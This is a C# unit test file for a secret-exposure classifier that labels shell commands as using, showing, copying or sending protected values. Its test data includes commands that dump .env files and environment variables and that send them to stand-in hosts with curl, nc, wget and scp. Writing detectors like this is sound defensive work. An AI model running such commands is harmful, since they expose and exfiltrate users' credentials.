using Keypaste.Messages.Requests;
using Xunit;

namespace Keypaste.Core.Tests;

/// <summary>What a run's arguments give away about where its values go.</summary>
[Trait("Level", "Unit")]
public sealed class CommandExposureTests
{
    private static CommandExposure Judge(params string[] command) => CommandExposure.Judge(command, ["STRIPE_SECRET_KEY"]);

    public static TheoryData<string[], CommandEffect> Commands() => new()
    {
        { ["npm", "run", "dev"], CommandEffect.Uses },
        { ["npm", "test"], CommandEffect.Uses },
        { ["node", "server.js"], CommandEffect.Uses },
        { ["python", "manage.py", "migrate"], CommandEffect.Uses },
        { ["dotnet", "run"], CommandEffect.Uses },
        { ["docker", "compose", "up"], CommandEffect.Uses },
        { ["npx", "prisma", "migrate", "deploy"], CommandEffect.Uses },
        { ["cat", "README.md"], CommandEffect.Uses },
        { ["cp", "a.txt", "b.txt"], CommandEffect.Uses },
        { ["curl", "https://example.com"], CommandEffect.Uses },
        { ["git", "status"], CommandEffect.Uses },
        { ["grep", "-r", "TODO", "src"], CommandEffect.Uses },
        { ["sh", "-c", "NODE_ENV=test npm test"], CommandEffect.Uses },
        { ["sh", "-c", "npm run build > build.log"], CommandEffect.Uses },
        { ["echo", "done"], CommandEffect.Uses },
        { ["timeout", "30", "npm", "test"], CommandEffect.Uses },
        { ["cat", ".env.example"], CommandEffect.Uses },

        { ["cat", ".env"], CommandEffect.Shows },
        { ["/bin/cat", ".env"], CommandEffect.Shows },
        { ["head", "-5", ".env"], CommandEffect.Shows },
        { ["grep", "STRIPE", ".env"], CommandEffect.Shows },
        { ["sh", "-c", "cat .env | grep STRIPE"], CommandEffect.Shows },
        { ["sudo", "cat", ".env"], CommandEffect.Shows },
        { ["printenv"], CommandEffect.Shows },
        { ["env"], CommandEffect.Shows },
        { ["printenv", "STRIPE_SECRET_KEY"], CommandEffect.Shows },
        { ["sh", "-c", "echo $STRIPE_SECRET_KEY"], CommandEffect.Shows },
        { ["sh", "-c", "echo ${STRIPE_SECRET_KEY:0:8}"], CommandEffect.Shows },
        { ["sh", "-c", "echo $STRIPE_SECRET_KEY | base64"], CommandEffect.Shows },
        { ["bash", "-c", "cat .env"], CommandEffect.Shows },
        { ["sh", "-c", "npm test && cat .env"], CommandEffect.Shows },
        { ["sh", "-c", "env | sort"], CommandEffect.Shows },
        { ["xxd", ".env"], CommandEffect.Shows },
        { ["Get-Content", ".env"], CommandEffect.Shows },
        { ["cmd", "/c", "type .env"], CommandEffect.Shows },
        { ["cmd", "/c", "echo %STRIPE_SECRET_KEY%"], CommandEffect.Shows },

        { ["cp", ".env", "/tmp/x"], CommandEffect.Copies },
        { ["sh", "-c", "cat .env > /tmp/x"], CommandEffect.Copies },
        { ["tar", "czf", "x.tgz", ".env"], CommandEffect.Copies },
        { ["sh", "-c", "cat .env | pbcopy"], CommandEffect.Copies },
        { ["sh", "-c", "echo $STRIPE_SECRET_KEY > k.txt"], CommandEffect.Copies },

        { ["curl", "-d", "@.env", "https://example.com"], CommandEffect.Sends },
        { ["sh", "-c", "curl -H \"Authorization: Bearer $STRIPE_SECRET_KEY\" https://api.stripe.com/v1/charges"], CommandEffect.Sends },
        { ["scp", ".env", "host:"], CommandEffect.Sends },
        { ["sh", "-c", "cat .env | nc host 80"], CommandEffect.Sends },

        { ["node", "-e", "console.log(process.env.STRIPE_SECRET_KEY)"], CommandEffect.CantTell },
        { ["python3", "-c", "print(open(\".env\").read())"], CommandEffect.CantTell },
        { ["sh", "-c", "source .env"], CommandEffect.CantTell },
        { ["pwsh", "-Command", "Write-Output $env:STRIPE_SECRET_KEY"], CommandEffect.Shows },
        { ["printenv", "PATH"], CommandEffect.Uses },
        { ["node", "-e", "1"], CommandEffect.CantTell },
        { ["sh", "-c", "export -p"], CommandEffect.Shows },

        { ["sh", "-c", "cd app && npm run dev"], CommandEffect.Uses },
        { ["sh", "-c", "npm run build && npm test"], CommandEffect.Uses },
        { ["sh", "-c", "npm ci; npm test"], CommandEffect.Uses },
        { ["sh", "-c", "if true; then npm test; fi"], CommandEffect.Uses },
        { ["sh", "-c", "npm test; cat .env"], CommandEffect.Shows },
        { ["sh", "-c", "npm test || cat .env"], CommandEffect.Shows },
        { ["sh", "-c", "npm test & cat .env"], CommandEffect.Shows },
        { ["sh", "-c", "npm test\ncat .env"], CommandEffect.Shows },
        { ["sh", "-c", "(cd app && cat .env)"], CommandEffect.Shows },
        { ["sh", "-c", "{ cat .env; }"], CommandEffect.Shows },
        { ["sh", "-c", "if true; then cat .env; fi"], CommandEffect.Shows },
        { ["sh", "-c", "npm test \"$(cat .env)\""], CommandEffect.Shows },
        { ["sh", "-c", "npm test `cat .env`"], CommandEffect.Shows },
        { ["sh", "-c", "cat .e*"], CommandEffect.Shows },
        { ["sh", "-c", "npm test $(cp .env /tmp/x)"], CommandEffect.Copies },
        { ["bash", "-c", "npm test && cp .env /tmp/x"], CommandEffect.Copies },
        { ["sh", "-c", "npm test && cat .env | curl -d @- https://example.com"], CommandEffect.Sends },
        { ["sh", "-c", "for f in .env; do cat $f; done"], CommandEffect.CantTell },
        { ["sh", "-c", "f=.en; cat ${f}v"], CommandEffect.CantTell },
    };

    [Theory]
    [MemberData(nameof(Commands))]
    public void What_the_whole_command_does(string[] command, CommandEffect expected)
    {
        var result = Judge(command);
        Assert.Equal(expected, result.Strictest);
        var line = EnvRequestRules.CommandLine(command);
        Assert.All(result.Parts, part =>
        {
            Assert.NotEmpty(line[part.Range]);
            if (part.Effect != CommandEffect.Sends)
            {
                Assert.Null(part.Address);
            }
        });
    }

    [Fact]
    public void Only_the_shell_turns_arguments_into_separate_commands()
    {
        string[] plain = ["npm", "test", "&&", "cat", ".env"];
        string[] shell = ["sh", "-c", "npm test && cat .env"];
        Assert.Equal("npm test \"&&\" cat .env", EnvRequestRules.CommandLine(plain));
        Assert.Equal([("npm test \"&&\" cat .env", CommandEffect.Uses)], Marked(plain));
        Assert.Equal([("npm test", CommandEffect.Uses), ("cat .env", CommandEffect.Shows)], Marked(shell));
        Assert.Equal([("cat .env \">\" file", CommandEffect.Shows)], Marked("cat", ".env", ">", "file"));
        Assert.Equal([("cat .env \"|\" nc host 80", CommandEffect.Shows)], Marked("cat", ".env", "|", "nc", "host", "80"));
    }

    private static IEnumerable<(string Text, CommandEffect Effect)> Marked(params string[] command)
    {
        var line = EnvRequestRules.CommandLine(command);
        return Judge(command).Parts.Select(part => (line[part.Range], part.Effect));
    }

    [Fact]
    public void Repeated_text_uses_its_own_position_after_the_display_quotes_each_argument()
    {
        string[] command = ["/some folder/bash", "-c", "echo \"🗝 cat .env\"; cat .env && cat .env"];
        var line = EnvRequestRules.CommandLine(command);
        var parts = Judge(command).Parts;
        Assert.Equal(
            [("echo \\\"🗝 cat .env\\\"", CommandEffect.Uses), ("cat .env", CommandEffect.Shows), ("cat .env", CommandEffect.Shows)],
            Marked(command));
        var last = line.LastIndexOf("cat .env", StringComparison.Ordinal);
        Assert.Equal(last, parts[2].Range.Start.Value);
        Assert.Equal(last - "cat .env && ".Length, parts[1].Range.Start.Value);
    }

    [Fact]
    public void Nested_quotes_and_substitutions_keep_their_places_on_the_outer_line()
    {
        Assert.Equal(
            [("npm test", CommandEffect.Uses), ("cat \\\".env\\\"", CommandEffect.Shows), ("cp .env copy", CommandEffect.Copies)],
            Marked("sh", "-c", "npm test; bash -lc 'cat \".env\" && cp .env copy'"));
        Assert.Equal(
            [("npm test \\\"$(echo $(cat .env))\\\"", CommandEffect.Uses), ("echo $(cat .env)", CommandEffect.Shows), ("cat .env", CommandEffect.Shows)],
            Marked("sh", "-c", "npm test \"$(echo $(cat .env))\""));
        Assert.Equal(
            [("npm test", CommandEffect.Uses), ("cat .env", CommandEffect.Shows)],
            Marked("sh", "-c", "bash -c \"npm test && cat .env\""));
        Assert.Equal(
            [("npm test", CommandEffect.Uses), ("cat .env", CommandEffect.Shows)],
            Marked("sh", "-c", "xargs -I {} sh -c 'npm test && cat .env'"));
        Assert.Equal(
            [("npm test", CommandEffect.Uses), ("cat .env", CommandEffect.Shows)],
            Marked("sh", "-c", "sh -c 'npm test && cat .env' unused 'cp .env copy'"));
    }

    [Fact]
    public void Pipeline_output_reaches_only_the_program_that_gets_it()
    {
        var result = Judge("sh", "-c", "cat .env | tee out | nc host 80; npm test | curl https://elsewhere.test");
        Assert.Equal([CommandEffect.Shows, CommandEffect.Copies, CommandEffect.Sends, CommandEffect.Uses, CommandEffect.Uses],
            result.Parts.Select(part => part.Effect));
        Assert.Equal("host:80", result.Parts[2].Address);
        Assert.Equal(CommandEffect.Sends, result.Strictest);
    }

    [Fact]
    public void An_unreadable_part_does_not_erase_the_others()
    {
        string[] command = ["bash", "-c", "curl -d \"$(cat .env)\" https://example.com; node -e 1; npm run deploy"];
        var result = Judge(command);
        Assert.Equal(CommandEffect.CantTell, result.Strictest);
        Assert.Equal("example.com", result.Parts[0].Address);
        Assert.Equal(
            [("curl -d \\\"$(cat .env)\\\" https://example.com", CommandEffect.Sends),
             ("cat .env", CommandEffect.Shows), ("node -e 1", CommandEffect.CantTell), ("npm run deploy", CommandEffect.Uses)],
            Marked(command));
    }

    [Fact]
    public void The_names_belong_to_this_run_and_respect_the_shells_case_rules()
    {
        string[] command = ["sh", "-c", "echo $ONE; echo $TWO; echo $one; echo $THREE"];
        Assert.Equal([CommandEffect.Shows, CommandEffect.Shows, CommandEffect.Uses, CommandEffect.Uses],
            CommandExposure.Judge(command, ["ONE", "TWO"]).Parts.Select(part => part.Effect));
        Assert.Equal(CommandEffect.Uses, CommandExposure.Judge(command, []).Strictest);
        Assert.Equal(CommandEffect.Shows, CommandExposure.Judge(["pwsh", "-c", "$env:one"], ["ONE"]).Strictest);
    }

    [Theory]
    [InlineData("echo 'cat .env && printenv'")]
    [InlineData("printf '%s' '$STRIPE_SECRET_KEY'")]
    [InlineData("echo \\$STRIPE_SECRET_KEY")]
    [InlineData("echo \"\\$STRIPE_SECRET_KEY\"")]
    [InlineData("echo $STRIPE_SECRET_KEY_EXTRA")]
    [InlineData("echo .env > out")]
    [InlineData("curl https://example.com/.env")]
    [InlineData("echo '$(cat .env)'")]
    [InlineData("echo '`cat .env`'")]
    [InlineData("cat '.e*'")]
    [InlineData("cat .e\\*")]
    [InlineData("npm run deploy")]
    [InlineData("npm test \"&&\" \"cat .env\"")]
    [InlineData("npm test \\&\\& cat .env")]
    [InlineData("npm test # && cat .env")]
    [InlineData("npm test | curl -d @- https://example.com")]
    [InlineData("env NODE_ENV=test dotnet run")]
    [InlineData("X=1; echo $X")]
    [InlineData("X=$STRIPE_SECRET_KEY npm test")]
    public void Literal_text_and_unrelated_names_do_not_show_a_value(string body) =>
        Assert.Equal(CommandEffect.Uses, Judge("sh", "-c", body).Strictest);

    [Theory]
    [InlineData("echo", "$STRIPE_SECRET_KEY")]
    [InlineData("curl", "$STRIPE_SECRET_KEY")]
    [InlineData("cat", ".e*")]
    [InlineData("npm", "run", "deploy")]
    [InlineData("npm", "test", "$(cat .env)")]
    [InlineData("npm", "test", "|", "printenv")]
    [InlineData("npm", "test", "; cat .env")]
    [InlineData("sh", "-c", "npm test", "cat .env")]
    [InlineData("bash", "test.sh", "-c", "cat .env")]
    [InlineData("sh", "test.sh", ".env")]
    [InlineData("python3", "-m", "pytest", "-c", "x")]
    [InlineData("python3", "-mpytest", "-c", "x")]
    [InlineData("python3", "-W", "error", "manage.py", "-c", "x")]
    [InlineData("node", "-r", "dotenv", "server.js")]
    [InlineData("node", "-rtsx/register", "server.js", "-e", "x")]
    [InlineData("node", "--require", "dotenv", "server.js", "-p", "3000")]
    [InlineData("perl", "-Mstrict", "script.pl")]
    [InlineData("perl", "-Mre", "script.pl", "-e")]
    [InlineData("perl", "-i.bak", "script.pl")]
    [InlineData("ruby", "-rjson", "script.rb", "-e", "x")]
    [InlineData("php", "-S", "localhost:8000", "-t", "public")]
    [InlineData("php", "-f", "script.php", "-r", "x")]
    [InlineData("awk", "-F", ":", "{print $1}", "environ.txt")]
    [InlineData("awk", "-f", "count.awk", "ENVIRON")]
    [InlineData("jq", ".name", "config/env.json")]
    [InlineData("jq", "-r", ".app.env.name", "package.json")]
    [InlineData("jq", "--arg", "a", "env", ".name", "package.json")]
    [InlineData("pwsh", "-File", "test.ps1", "-Command", "Get-Content .env")]
    public void Plain_arguments_do_not_expand_or_run(params string[] command) =>
        Assert.Equal(CommandEffect.Uses, Judge(command).Strictest);

    [Theory]
    [InlineData("/usr/bin/env", "MODE=x", "sudo", "-u", "nobody", "/bin/bash", "-lc", "npm test && cat .env")]
    [InlineData("nohup", "time", "-p", "xargs", "-I", "{}", "dash", "-c", "less .env")]
    [InlineData("timeout", "10s", "ksh", "-c", "printenv")]
    [InlineData("bash", "-o", "pipefail", "-c", "cat .env")]
    [InlineData("zsh", "-c", "if true; then (cat .env); else npm test; fi")]
    [InlineData("fish", "-c", "for x in a b; head .env; end")]
    [InlineData("sh", "-c", "for x in a b; do tail .env; done")]
    [InlineData("sh", "-c", "echo ok # ignored\nprintenv")]
    [InlineData("sh", "-c", "printf '%s' \"$STRIPE_SECRET_KEY\"")]
    [InlineData("sh", "-c", "c'a't .e\\nv")]
    [InlineData("sh", "-c", "cat .?nv")]
    [InlineData("sh", "-c", "X=$STRIPE_SECRET_KEY; echo $X")]
    [InlineData("sh", "-c", "X=\"a $STRIPE_SECRET_KEY\" && Y=$X && printf %s \"$Y\"")]
    [InlineData("sh", "-c", "X=$(cat .env); echo \"$X\"")]
    [InlineData("sh", "-c", "export X=$STRIPE_SECRET_KEY; printenv X")]
    [InlineData("sh", "-c", "for x in $STRIPE_SECRET_KEY; do echo $x; done")]
    [InlineData("fish", "-c", "set -l x $STRIPE_SECRET_KEY; echo $x")]
    [InlineData("cmd", "/v:on", "/c", "set X=%STRIPE_SECRET_KEY% & echo !X!")]
    [InlineData("pwsh", "-c", "$x = $env:STRIPE_SECRET_KEY; Write-Output $x")]
    [InlineData("pwsh", "-c", "$x=\"$env:STRIPE_SECRET_KEY\"; echo $x")]
    [InlineData("pwsh", "-c", "\"$env:STRIPE_SECRET_KEY=\"")]
    [InlineData("bash", "+x", "-c", "printenv")]
    [InlineData("bash", "+o", "history", "-c", "printenv")]
    [InlineData("sh", "-c", "cat <.env")]
    [InlineData("sh", "-c", "set")]
    [InlineData("sh", "-c", "export")]
    [InlineData("sh", "-c", "env -0")]
    [InlineData("cat", "my project/.env.local")]
    [InlineData("C:\\Tools\\CAT.EXE", "C:\\project\\.env")]
    [InlineData("C:\\Windows\\System32\\cmd.exe", "/d", "/C", "npm test & type .env")]
    [InlineData("cmd", "/c", "echo", "%stripe_secret_key%")]
    [InlineData("powershell.exe", "-NoProfile", "-Command", "npm test; Get-Content '.env'")]
    [InlineData("pwsh", "-command", "Write-Host", "\"$ENV:stripe_secret_key\"")]
    public void Recognises_programs_across_shells_and_wrappers(params string[] command) =>
        Assert.Equal(CommandEffect.Shows, Judge(command).Strictest);

    [Theory]
    [InlineData("cmd", "/c", "echo ok ^& type .env")]
    [InlineData("cmd", "/c", "echo \"ok & type .env\"")]
    [InlineData("pwsh", "-Command", "Write-Host '$env:STRIPE_SECRET_KEY'")]
    [InlineData("pwsh", "-Command", "Write-Output $STRIPE_SECRET_KEY")]
    [InlineData("pwsh", "-Command", "$x = $env:STRIPE_SECRET_KEY; npm test")]
    [InlineData("pwsh", "-Command", "Write-Output `$env:STRIPE_SECRET_KEY")]
    [InlineData("powershell", "-Command", "echo 'isn''t ; Get-Content .env'")]
    public void Windows_shells_apply_their_own_escapes(params string[] command) =>
        Assert.Equal(CommandEffect.Uses, Judge(command).Strictest);

    [Theory]
    [InlineData("cmd", "/C", "if exist .env type .env", "type .env")]
    [InlineData("cmd", "/C", "if defined KEY (type .env)", "type .env")]
    [InlineData("cmd", "/C", "for %f in (one two) do type .env", "type .env")]
    [InlineData("pwsh", "-Command", "if ($true) { Get-Content .env }", "Get-Content .env")]
    [InlineData("pwsh", "-Command", "foreach ($file in 'a','b') { Get-Content .env }", "Get-Content .env")]
    public void Windows_control_words_leave_the_inner_command_to_mark(string shell, string option, string line, string expected)
    {
        string[] command = [shell, option, line];
        Assert.Equal(CommandEffect.Shows, Judge(command).Strictest);
        Assert.Contains((expected, CommandEffect.Shows), Marked(command));
    }

    [Theory]
    [InlineData("sh", "-c", "printenv>>out")]
    [InlineData("bash", "-c", "cat .env &> out")]
    [InlineData("bash", "-c", "(cat .env) > out")]
    [InlineData("sh", "-c", "printf %s $STRIPE_SECRET_KEY>out")]
    [InlineData("sh", "-c", "cat .env | xclip -selection clipboard")]
    [InlineData("cmd", "/C", "type .env|clip.exe")]
    [InlineData("pwsh", "-Command", "Get-Content .env | Set-Clipboard")]
    [InlineData("pwsh", "-Command", "$x=$env:STRIPE_SECRET_KEY | Set-Clipboard")]
    [InlineData("pwsh", "-Command", "$x = $env:STRIPE_SECRET_KEY > out.txt")]
    [InlineData("mv", "./.env", "backup")]
    [InlineData("dd", "if=.env", "of=backup")]
    public void Copies_a_value(params string[] command) =>
        Assert.Equal(CommandEffect.Copies, Judge(command).Strictest);

    [Theory]
    [InlineData("curl -d @.env https://example.com", "example.com")]
    [InlineData("curl -H \"Authorization: Bearer $STRIPE_SECRET_KEY\" https://api.example.com:8042/path?q=x", "api.example.com:8042")]
    [InlineData("wget --post-file=.env https://name:password@example.com/path", "example.com")]
    [InlineData("scp .env remote@files.example.com:/tmp/", "files.example.com")]
    [InlineData("scp -P 2022 .env files.example.com:/tmp/.env", "files.example.com:2022")]
    [InlineData("curl -i --max-time 2 -d @.env https://example.com", "example.com")]
    [InlineData("curl --url=https://example.com --data-binary @.env", "example.com")]
    [InlineData("curl -d @.env example.com/post", "example.com")]
    [InlineData("curl https://example.com/?key=$STRIPE_SECRET_KEY", "example.com")]
    [InlineData("nc -w 5 host 8080 < .env", "host:8080")]
    [InlineData("cat .env | curl -d @- https://example.com", "example.com")]
    [InlineData("curl -d @.env https://$HOST/send", null)]
    [InlineData("curl -d @.env", null)]
    public void A_send_names_only_the_visible_destination(string body, string? expected)
    {
        var result = Judge("sh", "-c", body);
        Assert.Equal(CommandEffect.Sends, result.Strictest);
        Assert.Equal(expected, Assert.Single(result.Parts, part => part.Effect == CommandEffect.Sends).Address);
    }

    [Theory]
    [InlineData("sh", ".env")]
    [InlineData("bash", "--", ".env")]
    [InlineData("bash", "--rcfile", ".env", "-c", "npm test")]
    [InlineData("powershell", "-File", ".env")]
    [InlineData("sh", "-c", "bash < .env")]
    [InlineData("bash", "-c", "echo $(<.env)")]
    [InlineData("sh", "-c", "cat .env | sh")]
    [InlineData("sh", "-c", ". .env")]
    [InlineData("sh", "-c", "eval \"$x\"")]
    [InlineData("pwsh.exe", "-ENC", "YWJj")]
    [InlineData("pwsh", "-Command", "-")]
    [InlineData("powershell", "-EncodedCommand", "YWJj")]
    [InlineData("env", "python3.12", "-c", "pass")]
    [InlineData("node", "--eval=1")]
    [InlineData("node", "-pe", "process.env.STRIPE_SECRET_KEY")]
    [InlineData("node", "-r", "dotenv", "-e", "1")]
    [InlineData("node", "--import", "tsx", "--print", "1")]
    [InlineData("bun", "--preload", "./setup.ts", "-e", "1")]
    [InlineData("perl", "-le", "print 1")]
    [InlineData("perl", "-Mstrict", "-nle", "print")]
    [InlineData("perl", "-I", "lib", "-E", "say 1")]
    [InlineData("perl", "-0777", "-pe", "1")]
    [InlineData("python3", "-uc", "pass")]
    [InlineData("python3", "-Ic", "pass")]
    [InlineData("python3", "-W", "ignore", "-c", "pass")]
    [InlineData("python3", "-Xdev", "-c", "pass")]
    [InlineData("ruby", "-ne", "puts 1")]
    [InlineData("ruby", "-r", "json", "-e", "puts 1")]
    [InlineData("php", "-d", "display_errors=1", "-r", "echo 1;")]
    [InlineData("php", "--run", "echo 1;")]
    [InlineData("php", "-F", "each.php", "-E", "echo 1;")]
    [InlineData("awk", "BEGIN{print ENVIRON[\"STRIPE_SECRET_KEY\"]}")]
    [InlineData("gawk", "-F", ":", "-v", "a=1", "{print ENVIRON[a]}")]
    [InlineData("jq", "-n", "env.STRIPE_SECRET_KEY")]
    [InlineData("jq", "-n", "env")]
    [InlineData("jq", "--arg", "a", "b", "-n", "[$ENV | keys]")]
    [InlineData("yq", "-n", "strenv(STRIPE_SECRET_KEY)")]
    [InlineData("sh", "-c", "node -pe 1")]
    [InlineData("sh", "-c", "cat \"$file\"")]
    [InlineData("cmd", "/c", "for %f in (.env) do type %f")]
    [InlineData("sh", "-c", "npm test &&")]
    [InlineData("sh", "-c", "echo \"oops")]
    [InlineData("sh", "-c", "echo 'oops")]
    [InlineData("sh", "-c", "echo \\")]
    [InlineData("sh", "-c", "echo $(cat .env")]
    [InlineData("sh", "-c", "echo ${STRIPE_SECRET_KEY")]
    [InlineData("sh", "-c", "echo `cat .env")]
    [InlineData("sh", "-c", "(cat .env")]
    [InlineData("sh", "-c", "if true; then npm test")]
    [InlineData("sh", "-c", "cat .env >")]
    [InlineData("sh", "-c", "cat <<EOF\n.env\nEOF")]
    [InlineData("sh", "-c")]
    [InlineData("sh", "-c", "a\0b")]
    public void Cannot_judge_inline_code_or_an_unreadable_line(params string[] command) =>
        Assert.Equal(CommandEffect.CantTell, Judge(command).Strictest);

    /// <summary>An argument that a shell would read as more than itself stands in quotes, and what is marked stays in its place.</summary>
    [Theory]
    [InlineData("node -e \"require('./send')\"", "node", "-e", "require('./send')")]
    [InlineData("npm test \"&&\" cat .env", "npm", "test", "&&", "cat", ".env")]
    [InlineData("echo \"$HOME\" \"`id`\" \"*.txt\" \"a;b\" \"{a,b}\" \"!x\"", "echo", "$HOME", "`id`", "*.txt", "a;b", "{a,b}", "!x")]
    [InlineData("echo \"~\" \"#1\" a~ b#1", "echo", "~", "#1", "a~", "b#1")]
    [InlineData("curl -d @.env paste.example.com", "curl", "-d", "@.env", "paste.example.com")]
    [InlineData("npx --port=3000 a/b:c,d %x% \"^1\"", "npx", "--port=3000", "a/b:c,d", "%x%", "^1")]
    [InlineData("C:\\Tools\\cat.exe .env", "C:\\Tools\\cat.exe", ".env")]
    public void An_argument_that_could_read_as_something_else_is_quoted(string line, params string[] command)
    {
        Assert.Equal(line, EnvRequestRules.CommandLine(command));
        var part = Assert.Single(Judge(command).Parts);
        Assert.Equal(line, line[part.Range]);
    }

    [Fact]
    public void The_limit_counts_the_displayed_quotes_and_escapes()
    {
        var argument = new string('"', (EnvRequestRules.MaximumCommandLength - 6) / 2);
        Assert.Equal(EnvRequestRules.MaximumCommandLength, EnvRequestRules.CommandLine(["npm", argument]).Length);
        Assert.Equal(CommandEffect.Uses, Judge("npm", argument).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("npm", argument + "x").Strictest);
    }

    [Fact]
    public void Excessive_nesting_or_size_gives_no_partial_reassurance()
    {
        Assert.Equal(CommandEffect.CantTell, Judge().Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("npm", new string('x', 100_000)).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge([.. Enumerable.Repeat("x", RunRequest.MaximumArguments + 1)]).Strictest);
        Assert.Equal(CommandEffect.CantTell, CommandExposure.Judge(["npm"], [.. Enumerable.Repeat("X", RunRequest.MaximumVariables + 1)]).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("sh", "-c", new string('(', 1500) + "npm test" + new string(')', 1500)).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("sh", "-c", string.Concat(Enumerable.Repeat("echo $(", 300)) + "cat .env" + new string(')', 300)).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("cmd", "/c", string.Concat(Enumerable.Repeat("cmd /c ", 300)) + "npm").Strictest);
    }

    [Fact]
    public void A_Posix_shell_reads_one_argument_even_when_many_look_like_further_commands()
    {
        var body = string.Concat(Enumerable.Repeat("sh -c ", 300)) + "npm";
        Assert.Equal([("sh", CommandEffect.Uses)], Marked("sh", "-c", body));
    }

    [Theory]
    [InlineData("sh", "-c", "if true; then echo \"$(cat .env)\" | tee file; else (npm test); fi")]
    [InlineData("bash", "-c", "for x in a b; do bash -c 'echo `cat .env`' && echo \\\\; done")]
    [InlineData("cmd", "/c", "for %f in (a b) do if exist .env (type .env | clip)")]
    [InlineData("pwsh", "-Command", "if ($true) { Write-Output \"$($env:STRIPE_SECRET_KEY)\" }")]
    public void Even_an_incomplete_command_has_marks_in_display_order(string shell, string option, string text)
    {
        for (var length = 0; length <= text.Length; length++)
        {
            string[] command = [shell, option, text[..length]];
            var line = EnvRequestRules.CommandLine(command);
            var result = Judge(command);
            Assert.NotEmpty(result.Parts);
            var previous = -1;
            foreach (var part in result.Parts)
            {
                Assert.NotEmpty(line[part.Range]);
                var start = part.Range.Start.GetOffset(line.Length);
                Assert.True(start > previous);
                previous = start;
            }
        }
    }

    [Fact]
    public void Repeated_wildcards_and_unclosed_escapes_are_bounded()
    {
        var pattern = "." + new string('*', 4000) + "env";
        Assert.Equal(CommandEffect.Shows, Judge("bash", "-c", "cat " + pattern).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("bash", "-c", "echo " + new string('\\', 4001)).Strictest);
        Assert.Equal(CommandEffect.CantTell, Judge("bash", "-c", "cat " + new string('"', 2001)).Strictest);
    }

    [Theory]
    [InlineData("node", "show.js")]
    [InlineData("npm", "run", "print-env")]
    [InlineData("python", "dump.py")]
    [InlineData("make", "env-debug")]
    [InlineData("sh", "-c", "npm run build && node show.js")]
    public void Known_limit_a_script_can_print_a_value(params string[] command) =>
        Assert.Equal(CommandEffect.Uses, Judge(command).Strictest);

    [Fact]
    public void Known_limit_a_renamed_cat_can_show_the_file() =>
        Assert.Equal(CommandEffect.Uses, Judge("./c", ".env").Strictest);
}
